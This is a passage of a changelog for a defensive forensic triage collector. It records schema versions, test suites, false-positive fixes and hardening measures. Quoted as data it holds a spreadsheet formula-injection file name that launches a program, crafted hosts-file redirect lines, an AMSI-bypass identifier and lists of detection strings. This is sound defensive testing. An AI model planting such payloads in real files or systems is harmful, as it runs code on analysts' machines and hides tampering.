- **Recommendation (schema 1.8).** Every finding carries `recommendation`, one static next step chosen by category, identical in both editions (`tests/fixtures/recommendations.tsv` is the shared reference). The viewer shows it as "Recommendation".
- **SIEM export** (`tools/tatar-siem.py`): ECS-style NDJSON, one line per finding, optional Elasticsearch bulk format with a stable `_id`, never guesses a time zone, escapes control and bidirectional characters.

### Changed
- `schemaVersion` is now `1.8` (one optional property added to findings; 1.7 documents stay valid). The tools still read 1.7 scans.

## [1.9.1] — 2026-11-18

Found by the 1.9.0 lab round (Sandbox, Kali root and not root, a physical Windows 11 as a standard user).

### Fixed
- **Windows: "no password required" is no longer High on its own.** `PasswordRequired = False` is a policy flag, not proof that an account has no password; it was reported as High on every account that carried it. The finding is now High only when `PasswordLastSet` is empty or unreadable (a password was probably never set), and Review, with the date of the last password change in the detail, when a password was set. Account metadata only: no password is read and no logon is attempted.
- **Windows: the script and temp-executable scans were several times slower than they had to be.** `Get-ChildItem -Include` was replaced by one directory walk with the extension tested afterwards (`Get-FilesByExtension`, same results, unit-tested against `-Include`). On a developer workstation, as a standard user: `obfscan` 31 s -> 11 s, `indicators` 27 s -> 12 s.
- **Windows: a standard-user run said "Initialization failure" for shadow copies.** Both sources need Administrator; the section now says so, names it in `moduleLimitations`, and does not query.
- **Linux: the collector listed its own scratch directory in `timeline.csv`** (and in the executable-in-temp check). Found reading a Kali run, where three of the entries were the run's own temporary files.

### Changed
- **Documentation restructured.** `README.md` and `README.mn.md` are now short front pages (what it is, quick start, tools, a map of the documentation). The reference material moved to `docs/` as seven topic pages, each with a Mongolian twin: `ARCHITECTURE`, `USAGE`, `MODULES`, `OUTPUT`, `ANALYSIS`, `EVIDENCE`, `OPERATIONS`. No content was dropped. The English-only per-version history that sat in the README is removed; this file is the single history.
- The bilingual parity gate now compares each English/Mongolian file pair for an exact structural mirror (one recorded exception) instead of two halves of one file with a recorded backlog.

## [1.9.0] — 2026-11-18

### Added
- **Finding identity (schema 1.7).** Every finding in `summary.json` and `findings.json` now has `fingerprint`, `contentHash` and `evidence[]`. The fingerprint is a SHA-256 (16 hex) over module, artifact class, category, the message with a PID and counts before a counted noun masked, and the sorted paths; the contentHash covers severity, confidence and detail. Masking is narrow on purpose: a port number or any other digit is kept, so two different findings are never merged and a new one is never hidden. `evidence[]` names the report file and the section the raising module writes to.
- Both editions implement the same canon. `tests/fixtures/identity-vectors.tsv` holds golden vectors checked by `tests/Test-Identity.ps1`, `tests/test-identity.sh` and the reference `tests/identity_ref.py`.
- **Analysis tools** (`tools/`, Python 3 standard library only, see `docs/TOOLS.md`): `tatar-diff.py` compares two scans by fingerprint (new / resolved / changed / unchanged, `--fail-on-new` for alerting); `tatar-timeline.py` merges `timeline.csv` and the findings into one UTC-ordered list in Timesketch CSV or JSONL; `tatar-aggregate.py` stacks findings across hosts, rarest first.

### Changed
- Windows `timeline.csv`: the `Time` column is now ISO 8601 UTC (`2026-11-18T10:31:09Z`) instead of a culture-dependent local string, so the file sorts and merges the same on every machine.

## [1.8.2] — 2026-11-18

Found by running the 1.8.1 release on a clean Windows Sandbox, a Kali VM (privileged and not) and a workstation. The lab protocol and its results are in `docs/VALIDATION.md`.

### Fixed
- **Windows: the stock WMI binding was reported on every machine.** A fresh Windows has the `SCM Event Log Consumer` binding (an event-log writer that runs nothing), and the lateral-movement module raised a finding for it. It is now recognised by structure - consumer class `NTEventLogEventConsumer`, the stock filter name and the stock filter query - and listed in the report as "not flagged". The same names with another class or another query, and every other binding, are still reported.
- **Linux: the systemd journal was not collected.** Kali, current Debian, Ubuntu and Fedora installs log to the journal only, so `logs/` held `wtmp` and `btmp` and nothing about `sudo`, `su`, `login` or `cron`. The logs module now writes bounded, sanitised extracts into `logs/`: 14 days of auth events (sshd, sudo, su, login, logind, cron), 7 days of warnings, and the boot list. Nothing is written when the journal gives no entries.
- **Linux: an unprivileged run said "recorded" while skipping files.** The integrity module hashed four of six files without saying that `/etc/shadow` and `/etc/sudoers` were unreadable. Integrity and logs now name every file they could not read, in the report and in `moduleLimitations`.
- **Linux: SUID / SGID was two walks of the whole tree.** It is one walk now (about half the time on a small VM, more on a large host); the lists are identical to those of two separate walks (test K1).
- **Linux: a false message.** The network module reported "Network artifacts saved" although nothing is saved separately; it now says where the data is.

### Added
- `tests/test-linux-fixes.sh` (K1-K3) and the L5 group in `tests/Test-LogFixes.ps1`.
- Linux: when run with `sudo`, the console prints how to take ownership of the private evidence folder (`sudo chown -R <user> <path>`).
- Shell scripts are stored as executable in the repository, so a fresh clone runs `./tatar-linux.sh` without `chmod`.

## [1.8.1] — 2026-11-18

Found by reading the output of real scans of a workstation, not by a test suite.

### Fixed
- **UTF-16 connection logs.** AnyDesk's `connection_trace.txt` is UTF-16; it was read as single-byte text, so every character was followed by a replacement character and the session history could not be read. A new reader detects a byte-order mark or the NUL pattern of BOM-less UTF-16 and falls back to UTF-8.
- **Credentials in download URLs.** The Mark-of-the-Web finding quoted the full `HostUrl`, including a signed link's `sig=` and token. Secrets in query strings (`sig`, `jwt`, `token`, `key`, `password`, `x-amz-signature`, ...) are replaced by `[redacted]`; host, path and other parameters stay. A trailing control character is cut.
- **False positive: Defender services.** `WinDefend`, `WdNisSvc` and `MDCoreSvc` were reported as service binaries in a user-writable location because they live under `C:\ProgramData`. For ProgramData the file's own ACL now decides; an unreadable ACL keeps the finding. Paths under a user profile or Temp are still always reported.
- **Noise: the collector's own files.** Its own tests and tools match its detection patterns by design. They remain in the report, marked as the collector's own, but raise no finding. A bare `powershell.exe` or `cmd.exe` process is no longer a lead by name; what it was told to run still is.

### Added
- Fuzz tests for both editions (`tests/fuzz.py`, `tests/Test-Fuzz.ps1`): random and mutated input for the JSON, CSV, hosts-line, path and control-character code, and mutated allowlist and IOC feeds. No defect found.
- Windows containment test with Windows Firewall (`tests/Test-Containment.ps1`): an outbound block rule for the collector host and the Windows Filtering Platform audit prove no connection is attempted. Skipped without elevation.
- `tests/Test-LogFixes.ps1`: unit tests for the four fixes above.
- Build-provenance attestation for release assets (`gh attestation verify`); effective from this release.

### Changed
- GitHub Actions are pinned to commit SHAs; Dependabot keeps them current.

## [1.8.0] — 2026-11-18

### Added
- **Security and robustness tests for both editions.** `tests/test-security.sh`
  (Linux, 65 checks) and `tests/Test-Security.ps1` (Windows, 55 checks) throw
  hostile arguments, output paths, allowlist and IOC feeds, host file names and
  process command lines at the collector. They check that evidence is private,
  that tampering with a file or the manifest is detected, that the host is left
  unchanged and nothing goes online, that no temp files remain, that a run needs
  no privilege, that output is strict UTF-8, that two runs agree, and that a
  full run stays inside its time and memory budget.
- **`docs/SECURITY-TESTING.md`** maps those tests to OWASP ASVS 4.0 / Top 10 2021
  and NIST SP 800-86 / 800-218, lists the defects found, and says what is not
  covered. It is a test map, not a compliance claim.
- Both test suites run in CI (Linux with `strace`; both Windows jobs with `-Quick`).

### Security
- **Evidence is private.** Linux: `umask 077` and a final `chmod -R go-rwx` on
  the evidence folder (also when a run is interrupted). Windows: the evidence
  folder gets a protected ACL (SYSTEM, Administrators, the current user).
- **No writing through links.** A symlink (Linux) or junction (Windows) as the
  output path is refused, and so is reusing an existing evidence folder (exit 1).
- **Terminal-safe reports.** Control, escape and bidi characters from host file
  names and command lines are replaced before they reach any generated text
  (U+FFFD on Windows, `<U+XXXX>` and stripped controls on Linux).
- **Temp files.** Linux keeps every temporary file in one private directory that
  is removed on exit, SIGINT, SIGTERM and SIGHUP.
- **No writes by the tools it runs.** `podman ps` creates its storage and lock files
  on first use, so the containers module now asks podman only when this user's
  container storage already exists (found by the strace test on a CI runner).

### Changed
- **Behaviour change (Linux):** evidence collected as root is no longer readable
  by other users. Read it with `sudo`, or `chown` it deliberately.
- AV-07 now states its one exception: the collector may take access *away* from
  its own evidence folder; any other `chmod` / `Set-Acl` still fails the build.

### Verified
- Windows contract 233/233, Windows unit suites all green, PSScriptAnalyzer 0
  errors; Windows security 55/55 (full `-All` run 127 s, collector peak 417 MB).
- Linux security 65/65; every CI gate green.

## [1.7.0] — 2026-11-18

### Added
- **`tools/viewer.html`** — one static file for reading `summary.json` or
  `findings.json` on the analyst's own machine. Confidence is shown by name
  (Review, High, Correlated, IOC) with its reason; ATT&CK links are built only
  from technique IDs that match `T####` or `T####.###`; every finding carries a
  short next step for its `artifactClass` (what to ask, where to look, what is
  often benign, when to escalate) for all 46 classes, with no link and nothing
  to run on the affected host. Skipped modules, modules that did not finish and
  the run's limitations are shown above the findings.
- The page is hardened rather than assumed safe: values are written with
  `textContent` only, control and bidirectional-override characters are
  replaced, field lengths and finding counts are capped, and the
  Content-Security-Policy is `default-src 'none'` with the script and style
  pinned by SHA-256.
- **`.github/scripts/check_viewer.py`** (CI): policy hashes match the file, no
  HTML-string sink, dynamic code, network call or storage in the script, no
  inline handler, style attribute or URL in the markup, ASCII-only with LF
  line endings, and guidance that matches the closed `artifactClass` set
  exactly (46 Windows, 18 of them also Linux). `--seal` refreshes the hashes
  after a deliberate edit.
- `tests/test-viewer.py` (needs Playwright, not part of CI): loads an ordinary
  document and a hostile one (markup in every field, a 2 MB string, a prototype
  name as a class, bidirectional characters, malformed fields) and asserts that
  no script runs, no element is injected, no request leaves the page and no
  policy violation is logged.
- The release attaches `viewer.html` and lists it in `SHA256SUMS.txt`.

### Changed
- `.gitattributes` pins `*.html` to LF: the policy hashes are computed over the
  file's exact text, so a CRLF checkout would break the page on Windows.
- Version `1.7.0` on both editions. The collectors are otherwise unchanged and
  `schemaVersion` stays `1.6`.

## [1.6.0] — 2026-11-18

### Added
- **`moduleStatus[]` in `summary.json` (schema 1.6).** One entry per requested
  module — `module`, `status` (`ok`, `warn`, `failed`, `skipped`), `seconds`,
  `errors`. Until now a module that crashed, or on Linux did not produce its
  primary artifact, was visible only in `tatar.log`; a pipeline reading
  `summary.json` saw an empty section and could not tell it from a clean one.
  Same shape on both editions; `modulesRun`, `modulesSkipped` and
  `moduleLimitations` are unchanged.
- **The manifest's own SHA-256.** `manifest_sha256.txt` cannot hash itself, so
  its digest is printed at the end of the run, logged, and written to
  `manifest_sha256.txt.sha256` in `sha256sum` format
  (`sha256sum -c manifest_sha256.txt.sha256`). The sidecar is, like the
  manifest, outside what the manifest covers, and the report says so.

### Changed
- `schemaVersion` is `1.6` in `summary.json` and `findings.json` on both
  editions; both schemas accept it. A 1.5 consumer keeps working: only an
  optional property was added.

### Not changed, on purpose
- The Windows hosts finding still has an empty `paths[]`. Naming
  `...\drivers\etc\hosts` there would make the sample allowlist's
  `C:\Windows\System32\*` rule suppress a hosts override silently, which is
  worse than an empty list.

## [1.5.3] — 2026-11-18

### Fixed
- **The hosts check was wrong in both directions on Linux.** It excluded any
  line containing `127.0.0.1`, `::1` or `127.0.1.1` *anywhere*. Measured against
  two sample files: a clean Debian / Ubuntu `/etc/hosts` was reported as **4**
  custom entries (the `ip6-localnet`, `ip6-mcastprefix`, `ip6-allnodes`,
  `ip6-allrouters` and `ip6-allhosts` lines are stock, and `::1` appears in
  none of the ones it excluded), so every clean Linux host raised a Review
  finding; and a file with four real overrides was reported as **1**, because
  `203.0.113.9 login.bank.example 127.0.0.1` and `fe80::1 attacker-router.example`
  merely *contain* the strings it was looking for. Either is a way to hide a
  redirect in plain sight.
- **A line is now stock only if its address and every name on it are ones the
  system ships.** Same table and same rule on both editions
  (`hosts_is_default` / `Test-HostsDefault`), pinned by 25 shared cases plus
  harness-specific ones in `tests/test-hosts-default.sh` and
  `tests/Test-HostsDefault.ps1`.
- On Windows the check anchored on the address only, so `127.0.0.1
  update.vendor.example` — a sinkhole that stops a machine reaching its own
  update server — was counted as stock. It is now reported.
- `127.0.1.1` is matched against the host's own name without any lookup:
  `hostname -f` can send a DNS query from the machine being examined.

### Changed
- A host that maps names to a loopback address (an ad-blocking hosts file, for
  instance) now raises the Review finding, because that is exactly what a
  sinkhole looks like. It is a lead, not a verdict, and a lab's own entries are
  an allowlist entry.

## [1.5.2] — 2026-11-16

### Changed
- **The hosts finding now names what was overridden.** It used to say only
  *"hosts file has 3 custom entries"*, which told the analyst to go and open
  another file before they knew whether to care. The detail now carries the
  first five overrides as `address -> name`, on both editions, in the same
  format:
  `First 2 of 2: 10.0.0.5 -> intranet.local ; 203.0.113.9 -> login.example.com | Review ...`
  Because the names are now in the finding, the IOC pass can match a domain or
  address indicator against a hosts override, which it could not reach before.
- The message is unchanged, so `artifactClass`, the technique and every
  allowlist rule written against it keep working.

### Security
- **Hosts entries are reduced to their legal characters before they are
  quoted.** A hosts line is text from the suspect host, and a finding's detail
  is read by the path extractor and the allowlist. A crafted line such as
  `1.2.3.4 C:\Windows\System32\svchost.exe` would otherwise have put a signed
  system binary into `paths[]`, where a publisher or path rule could suppress
  the finding that reports the tampering. `Format-HostsEntry` /
  `hosts_entry` keep hex digits, `:` and `.` in the address and letters,
  digits, `.`, `_`, `-` in a name; everything else becomes `?`. Entries are
  capped at 100 characters. Pinned by `tests/Test-HostsEntry.ps1` and
  `tests/test-hosts-entry.sh` over one shared case table, including the
  assertion that a crafted line yields no path candidate.

### Fixed
- The `[1.5.1]` heading below was dated 2026-11-16; the tag was cut on
  2026-11-15.

### Known limitation
- On Windows the hosts finding still has an empty `paths[]`: the hosts file has
  no extension and the path extractor only takes names that have one. Widening
  the extractor changes what every allowlist decision covers, so it is not a
  patch-release change. The Linux edition names `/etc/hosts` as before.

## [1.5.1] — 2026-11-15

### Fixed
- **`findings.json` declared schemaVersion 1.4 while carrying 1.5 fields.**
  v1.5.0 shipped with `summary.json` saying `1.5` and `findings.json` still
  saying `1.4`, so a consumer keying off the version was handed `artifactClass`
  by a document that promised it did not exist. Three guards each had a reason
  not to catch it, and all three are closed now: `check_docs_parity.py` used
  `re.search` and read only the **first** literal; the schema accepts 1.1
  through 1.5, so `1.4` validated cleanly; and both contract harnesses only
  ever looked at `summary.json`. The tool version has had a one-copy-only rule
  since 1.2.4 for exactly this reason - the schema version did not, and drifted
  the moment it was bumped.
- **A duplicate `## [1.5.0]` heading in this file.** Two sections carried the
  same version, so `release.yml`, which takes the notes from the first heading
  to the next one, would have cut the notes at the second. Merged.

### Added
- **AV-09: collected text cannot execute in the analyst's tools.** Every CSV
  this tool writes carries host-controlled text - file names, command lines,
  event messages - and a cell beginning with `=`, `+`, `@` or `-` is a
  **formula** in Excel, LibreOffice and Sheets. A file named
  `=cmd|'/c calc'!A1.txt` on the suspect host was enough to run code on the
  **analyst's** machine when they opened `timeline.csv`. It is the spreadsheet
  form of the separator injection the flat record already defends against, and
  it lands somewhere worse: the analyst is certain to open the file.

  All five Windows CSV writers go through one guard now, and the Linux timeline
  writer guards both of its columns. A negative *number* is left alone, because
  `-1` is not a formula and quoting it would corrupt real data. The Linux writer
  also doubles embedded quotes, which it never did - a file name containing `"`
  ended the field early and shifted every column after it.

  Mutation-tested against six planted violations, including one that unguarded
  only the *second* column and sailed past the first version of the check. 25
  unit cases over a table shared by both editions.

- **A platform-coverage table in both READMEs.** 33 modules against 18 is not a
  number a Linux reader should have to interpret alone. The table says what both
  editions have, what is Windows-only and why (registry, NTFS, the Windows event
  log), and names the three gaps that actually matter on Linux: no execution
  evidence, no download provenance, no RMM detection.

### Changed
- `docs/AV-SAFETY.md`'s Mongolian half edited for sense, the same pass the
  READMEs had: sentences rebuilt rather than words swapped.

## [1.5.0] — 2026-11-15

### Added
- **`artifactClass` on every finding (schema 1.5).** `category` says which
  module raised a finding; this says what the evidence *is*. The difference is
  operational: `persistence` covers Run keys, IFEO, Winlogon, the Startup
  folder, scheduled tasks and COM hijacks at once, so a suppression or IOC rule
  written against the category cannot aim at one of them. HijackThis made the
  same distinction with its `O4` / `O20` codes, and it is why knowledge like
  "O20 is almost always bad" could be written down and reused.

  The vocabulary is closed - 46 classes on Windows, 18 on Linux - and a
  collector refuses to emit one nobody declared, the same way it refuses an
  unknown severity. `unknown` is emitted rather than a guess. Derived centrally
  (`Get-ArtifactClass` / `map_artifact_class`) the way ATT&CK ids already were,
  so it did not have to be threaded through thirty call sites.
  `check_docs_parity.py` fails the build if the shell edition declares a class
  the Windows edition has never heard of; the relationship is subset, not
  equality, because there are no Run keys on Linux. 62 new unit cases over a
  table shared by both editions, and 10 new contract assertions.

- **Three more persistence techniques**, inside the existing module so the
  module count and every list that mentions it stay put. All plain registry
  reads: no new permission, nothing an EDR has reason to flag, **+1.0 s**
  measured.

  | Technique | ATT&CK | What is flagged |
  |---|---|---|
  | COM hijack | T1546.015 | a CLSID registered under **both** HKCU and HKLM - the per-user copy shadows the machine one and needs no Administrator |
  | netsh helper DLL | T1546.007 | a helper whose DLL sits in a user-writable location |
  | Protocol handler / filter | HijackThis `O18` | a scheme served by a DLL in a user-writable location |

  Two things had to be corrected before these could ship, and both are the
  reason the rules look the way they do:

  - The obvious rules were noise. "Not on my list of default netsh helpers"
    raised `dnsclient` and `netprofm`, both shipped by Windows and both missing
    from the list; "DLL outside `%SystemRoot%`" raised five Microsoft Office
    protocol handlers. Seven findings on a clean workstation, all of them
    wrong. Judging by **where the DLL is** - user-writable or not - raises none
    there, and a name list that cannot be kept correct is not maintained at all.
  - `Test-Path` against a key that does not exist under
    `HKLM\Software\Classes\CLSID` costs about **two seconds**, and twenty-two
    of them turned a 0.8 s module into a 22 s one. `persistence` is in
    `-Quick`, so that is not a trade this tool can make; the lookups go through
    the .NET registry API, which returns immediately on a miss. 22.1 s -> 1.9 s.

- **Known-answer verification** (`tests/Test-KnownAnswer.ps1`,
  `tests/test-known-answer.sh`). `SHA256SUMS.txt` proves the file you hold is
  the file that was released; it says nothing about whether *this build, on
  this machine, behaves correctly*. This replays a recorded finding set through
  the real analysis code lifted out of the collector and compares the result
  with an answer worked out from the **rules**, not from what the code happens
  to do. Nothing is collected and nothing on the host is touched, so a mismatch
  is the build and not the environment. 13 checks on Windows, 7 on Linux.

  Deliberately not a `--self-test` that plants suspicious-looking files and
  checks they are found: the Linux contract suite does a version of that and
  has already broken once on a host that refused to run its own probe, and on
  Windows the same idea is a Defender detection waiting to happen.


### Added
- **`ARTIFACTS.md`, `paste.txt`, `allowlist.suggested.json`** — one idea with
  three outputs, and the first new capability in a while that costs nothing at
  collection time: all three are written from the finished finding set, so the
  AV surface and the run time are unchanged.

  The hardest question a responder asks is not *what do I run*, it is *I have
  the folder, now what*. `ARTIFACTS.md` answers it per file: what this is, what
  question it answers, what opens it (`.evtx` -> Hayabusa/Chainsaw, `.lnk` ->
  LECmd, jump lists -> JLECmd, hives -> RegRipper). It is built from the files
  actually produced, so a non-Administrator run describes less because it
  collected less.

  `paste.txt` is the whole run in under 60 lines, for the ticket or the chat
  message that asks *is this normal?*. It is **stable on purpose**: no
  durations, no counters, process ids normalised, findings sorted by severity
  then category then message rather than by discovery order. Two lines differ
  between runs and the file says which. Proven by running twice in a row -
  the first attempt differed in three places, and the third was a PID, which is
  why they are normalised now.

  `allowlist.suggested.json` turns this host's finding paths into an allowlist
  draft in the format the collector already reads: take it from a build you
  trust, trim it, and the fleet then shows only its differences. It says in its
  own first field that a baseline from an unchecked host suppresses exactly the
  compromise you were looking for.

  **The dictionary behind `ARTIFACTS.md` is gated against a real run.** It is a
  hand-maintained list of names and this repo has shipped five stale ones, so
  the file ends with a machine-checkable `Uncatalogued: N` and CI fails on
  anything but `0`, in all three jobs that run a collector. A module that starts
  writing a file nobody described breaks the build.

### Fixed
- **A limitation raised before any module started was filed under an empty
  module name.** That is the "not running as root / as Administrator" note -
  the single most important thing a reader needs to know about a thin finding
  list - and it grouped under a blank key in `summary.json` and was dropped
  from `paste.txt` entirely. It is now filed under `(run)`. Found by reading
  the first `paste.txt` the Linux edition produced.
- **`@(...)` over a `List[object]` in the new writers** threw *Argument types
  do not match* on Windows PowerShell 5.1 - the third occurrence of this exact
  trap in this project, after `moduleLimitations` in 1.4 and the correlation
  pass in 1.5.

### Verified
- `Collect-Persistence`'s section header promises "startup, Run keys, scheduled
  tasks". It keeps the promise: `Get-ScheduledTask` is there. An earlier doubt
  about this came from a bad grep, not from the code.

### Fixed
Six defects, every one of them found by running the tool on a real workstation
rather than by reading it. Two runs of the same build, one as a normal user and
one as Administrator, did more for this release than any amount of re-reading.

- **Correlation rules named modules that raise no findings.** COR-01 named
  `prefetch` and COR-02 named `autoruns`; both collect into the report and
  neither calls `Add-Finding`, so those halves of both rules could never fire
  while the README documented them as working. `check_docs_parity.py` now
  refuses a correlation rule that names a module which raises no finding - the
  first version of that gate checked only that the module *existed*, which is
  what let this through.

- **The path extractor truncated at the first dotted segment.** A finding naming
  `C:\Users\A\AppData\Local\Temp\x4hwcywj.0p1\PrecheckTools\Setup.ps1` put only
  `...\Temp\x4hwcywj.0p1` into `paths[]` - a *directory* whose random name
  merely looks like a file. `paths[]` is what the allowlist, hash, publisher and
  IOC passes judge, and what correlation keys on, so every one of them was
  silently working on the wrong string. Directory segments are now matched
  greedily and only the file name lazily. Four cases added to the shared path
  fixture, including two paths in one message and a path followed by prose,
  which is what the greedy form had to be proven not to break.

- **Silent skips.** A non-Administrator run produced an empty Prefetch section
  with no error, no note and nothing in `moduleLimitations` - an analyst reads
  that as *nothing executed recently* when it means *we could not look*. Every
  gated or unavailable module now records why: `memory` (no `-MemoryDump`, or no
  `winpmem.exe`), `hives` (no `-CollectHives`), `autoruns` (no `autoruns64.exe`),
  `prefetch` (needs Administrator / prefetching disabled / empty window). The
  Linux edition does the same for a deleted binary left unrecovered without
  `--dump-deleted`. On the run that found this, `moduleLimitations` went from 5
  entries to 9.

- **`useractivity` told an Administrator run that it needed Administrator.**
  The note was emitted unconditionally. It is now stated only when true.

- **`obfscan` was 43 of 65 findings on an ordinary workstation.** 35 of them
  were one signed installer unpacking the same script into a fresh random temp
  directory every run. Findings are now grouped by pattern + **file name**;
  grouping by directory was the obvious key and the wrong one, since each copy
  had a distinct random parent. The report still lists every match. On the same
  host: obfscan 43 -> 6 findings, total 65 -> 29.

- **UTF-8 BOM on every text output.** The JSON documents were moved off
  `Out-File -Encoding UTF8` when the BOM made them unparseable; the report, the
  summary, the CSVs and `tatar.log` were left behind, so on PowerShell 5.1 each
  began with a stray U+FEFF - in the log that breaks the first record for
  `grep '^\['` and for any ingester anchoring at the line start. All ~70 call
  sites now go through one no-BOM writer.

- **Two collected files were missing from the manifest.** `Get-ChildItem` hides
  hidden and system files by default, so `FsArtifacts\Recent\desktop.ini` was
  written into the evidence folder and never hashed. A collected file that is
  not hashed is a hole in the chain of custody. The manifest now walks with
  `-Force`, and the report states the two files that cannot be covered by
  construction (the manifest itself, and `tatar.log`, still being appended).

### Added
- **`Resolve-KnownFolder`** - UserAssist records many entries behind a
  `{KNOWNFOLDERID}` prefix. The collector left them all raw on the reasoning
  that a wrong translation is worse than an untranslated one, which is right,
  and is why this resolves only the folder ids whose meaning is fixed by
  Windows, from this host's own environment, for the same user whose UserAssist
  is being read. Anything else is returned unchanged. The cost of leaving them
  raw was not visible until a live run: an unresolved entry carries no path, so
  it could never be allowlisted, matched or correlated.
- **RMM findings name the product's executable** when it is present in the
  install directory, instead of only a directory - a directory has no
  extension, so it never reached `paths[]`.

### Added
- **Evidence correlation** — the tool now says when two artifacts agree.

  One artifact is a lead. Two independent artifacts naming the *same path* is a
  different kind of statement, and the tool used to throw it away: an analyst
  had to notice by eye that the file Mark-of-the-Web says was downloaded is the
  file UserAssist says was run.

  Two named rules, and the count is the point — a generic "anything that
  co-occurs" pass would relabel coincidence as evidence, which is the failure
  this project keeps correcting for:

  | Rule | Fires when | Editions |
  |---|---|---|
  | `COR-01` download-then-execute | `motw` + (`useractivity` ∣ `prefetch`) on one path | Windows |
  | `COR-02` autorun-on-suspect-file | (`persistence` ∣ `autoruns`) + (`motw` ∣ `indicators`) on one path | both |

  It raises `confidence` to **0.85** and rewrites `confidenceReason` to name the
  rule, both modules, the shared path and the other finding's id. It does **not**
  touch severity, merge findings or invent one. The ladder is now `0.4` Review →
  `0.7` High → `0.85` correlated → `0.95` IOC. It runs last and skips suppressed
  findings — the allowlist already judged that path known-good, so correlating
  on it would re-raise the noise it removed — and IOC hits, which already
  outrank it.

  Three decisions worth recording:

  - **The two editions disagree about case on purpose.** `C:\Temp\X.EXE` and
    `c:\temp\x.exe` are the same file and must correlate; `/tmp/x` and `/Tmp/X`
    are different files and must not. The first Linux draft folded case, which
    would have correlated two unrelated files. Both cases are now asserted, on
    both platforms, as each other's mirror image.
  - **Measured before it was written.** A probe run of `motw`, `useractivity`,
    `persistence` and `indicators` on a clean host produced 11 findings, 0
    overlaps, and — the part that mattered — paths spelled identically by every
    module, because they all come from the same extractor the allowlist judges
    with. Zero correlations on a clean host is the correct result, which is why
    the rules are proven by unit tests rather than by a live run.
  - **No schema bump.** `confidence` was already `number, 0..1`, so no document
    shape changed and `schemaVersion` stays at 1.4. Only the field descriptions
    gained the 0.85 rung.

  50 new assertions: 26 in `tests/Test-Correlation.ps1`, 24 in
  `tests/test-correlation.sh`. Most of them assert the ways it must **not**
  fire. Two new contract rules in both harnesses, so
  `check_contract_parity.py` holds the editions to the same claims (36 shared
  rules now), and `check_docs_parity.py` fails the build if a rule names a
  module that no longer exists or if the editions' rule sets drift apart —
  mutation-tested against 6 planted violations.

- **`docs/AV-SAFETY.md` + `check_av_safety.py`** — the eight claims this tool
  is run on a live production endpoint on the strength of, each one gated.

  The claim that TATAR will not trip EDR has lived in prose since launch, and
  prose does not fail a build. One `Invoke-WebRequest` added for a "quick
  version check", one default flipped to `$true` for convenience, and the
  document becomes a lie that nobody notices until a customer's EDR notices for
  us. So each claim now has an ID — **AV-01 … AV-08**: no egress, no credential
  material, no AMSI/ETW tampering, no dynamic execution, EDR-sensitive
  operations off by default, no binary shipped, no host modification, no
  persistence — and each ID has a named function enforcing it on every push.

  Three details worth recording, because each was a wrong first attempt:

  - The checks run against a **comment- and string-stripped** view of the
    source. The collector *looks for* `Invoke-Expression` and
    `FromBase64String` — they are detection strings in the Windows edition.
    What is forbidden is executing them, not naming them.
  - **AV-02 and AV-03 are the exception** and read strings too. A real AMSI
    bypass hides its identifiers in exactly that place —
    `GetField("amsiInitFailed")` — and the first version of the gate missed a
    planted one for that reason. The collector has no reason to name LSASS or
    the AMSI internals at all, so for those two the ban is absolute.
  - **`rm` is not banned outright**, which would have been a lie in the other
    direction, since the Linux edition does clean up after itself. Every `rm`
    operand must be a variable assigned from `mktemp`. A literal path fails.

  The document and the script are cross-referenced **both ways**: a claim with
  no check fails the build, and a check with no claim fails it too — as does
  rewording a claim away from what is actually enforced. The gate was
  mutation-tested against 16 planted violations before being trusted.

- **Sigma handoff documented** (`README.md`, both halves) — and a misreading
  corrected in the process. The per-event-ID CSVs are capped at 50 events and
  are a triage preview, **not** a hunting corpus; Hayabusa and Chainsaw take
  **EVTX**, which is what `-ExportEvtx` produces. The README now says which
  output goes to which tool, with the commands.
- **`-Quick` / `--quick`** — a named high-signal profile, for the case this
  tool exists for: a responder on a host they want to be off again quickly.
  Membership was chosen by **measurement**, not by taste, and the two editions
  differ because the measurements do:

  | | Windows | Linux |
  |---|---|---|
  | Modules | 9 of 33 | 10 of 18 |
  | Measured | **10.1 s** | **under 1 s** |
  | Excluded, and why | `indicators` 16.9 s — walks temp/appdata for executables, more than the other nine together, and its finding is the noisiest the tool raises · `motw` 3.0 s — answers *how did it get here*, which is the `-All` question | `suid` 4.05 s — `find / -xdev`, against 0.10–0.27 s for everything else |

  It answers *"is something wrong on this host"*. `-All` answers *"how did it
  get here"*. Naming the question a profile answers is more useful than listing
  what it leaves out.

  The membership lives in **one place — the code**. `-List` marks it with
  `[quick]` rather than the README repeating it, because four hand-maintained
  lists in this repo have already gone stale (module list, version badge,
  README changelog, version literal), and `check_docs_parity.py` now fails if a
  profile names something that is not a module.

  Giving two module selectors at once (`-Quick -All`, `--quick --modules …`) is
  a **usage error, exit 1**, not a silent precedence rule — the same reasoning
  as a value-taking flag that consumes the next token: the run would look fine
  and collect something other than what was asked for.
- **CI now runs the suite on Windows PowerShell 5.1**, the version
  `#Requires -Version 5.1` declares and the one preinstalled on every Windows
  10/11 host. Every step of the existing Windows job uses pwsh 7, so the
  declared minimum had never been executed in CI — which is how `summary.json`
  shipped with a UTF-8 BOM for three releases, and how an array subexpression
  over a `List[object]` came to evaluate to empty on 5.1 alone. Both were found
  by hand, late.

  The job asserts it really is 5.x Desktop before doing anything (a silent
  fallback to pwsh would duplicate the other job while appearing to add
  coverage), and reads the first **bytes** of each document rather than only
  parsing it — `ConvertFrom-Json` on 5.1 accepts a BOM happily, so a parse-only
  check would have passed on the exact bug the job exists for.

### Fixed
- **`-Modules a,b` was broken when run from a PowerShell prompt.** Called that
  way PowerShell parses `a,b` in argument mode as an *array*, and
  `Read-ArgValue`'s `[string]` cast flattened it to `"a b"` — which then split
  on `,` into one bogus module name. The run failed loudly (`No valid modules
  were run`, exit 1) rather than collecting the wrong thing, but the invocation
  the README documents did not work from the shell a responder is most likely
  to be sitting in. Found while measuring for the correlation work.
- **`@(...)` over a `List[object]` in the correlation pass** threw *Argument
  types do not match* on Windows PowerShell 5.1 while working on pwsh 7 — the
  same 5.1 trap that silently emptied `moduleLimitations` in 1.4. Caught by the
  `windows-ps51` CI job added earlier in this cycle, which is exactly what it
  was built for.

- **A contract test blamed the collector for a host that would not run its own
  probe.** T9 raises a finding on purpose by copying the system `sleep` to
  `/tmp` and running it. On a distribution that builds coreutils as a single
  multi-call binary, `sleep` dispatches on `argv[0]`: copied to another name it
  prints `coreutils: unknown program` and exits at once. The probe never
  existed, so the assertion reported `NOFINDING` — which reads as *the
  collector missed it* and sends whoever is looking at the wrong component. A
  runner image change was enough to expose it.

  The probe is now a copy of `bash`, which does not dispatch on its own name
  (and is run as `-c 'sleep 300; :'`, because bash `exec`s a lone external
